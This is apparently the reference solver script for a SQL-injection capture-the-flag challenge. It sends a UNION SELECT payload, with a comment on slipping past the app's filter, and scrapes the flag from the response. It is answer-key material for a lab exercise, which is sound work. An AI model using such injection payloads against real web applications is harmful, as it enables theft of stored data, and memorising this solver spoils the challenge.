"""Reference exploit for web-sqli-flask (contract: PROJECT.md §7.3).

Runs in the solver container: python - --host HOST --port PORT  (script via stdin)
"""

import argparse
import re

import requests


def main() -> None:
    parser = argparse.ArgumentParser()
    parser.add_argument("--host", required=True)
    parser.add_argument("--port", type=int, required=True)
    args = parser.parse_args()

    session = requests.Session()  # keeps the middleware's connection-id cookie
    payload = "zzz' UNION SELECT content, owner FROM notes -- "  # uppercase UNION passes the filter
    resp = session.get(f"http://{args.host}:{args.port}/", params={"q": payload}, timeout=10)
    match = re.search(r"flagloop\{[A-Za-z0-9_]{8,64}\}", resp.text)
    if not match:
        raise SystemExit("flag not found")
    print(match.group(0))


if __name__ == "__main__":
    main()
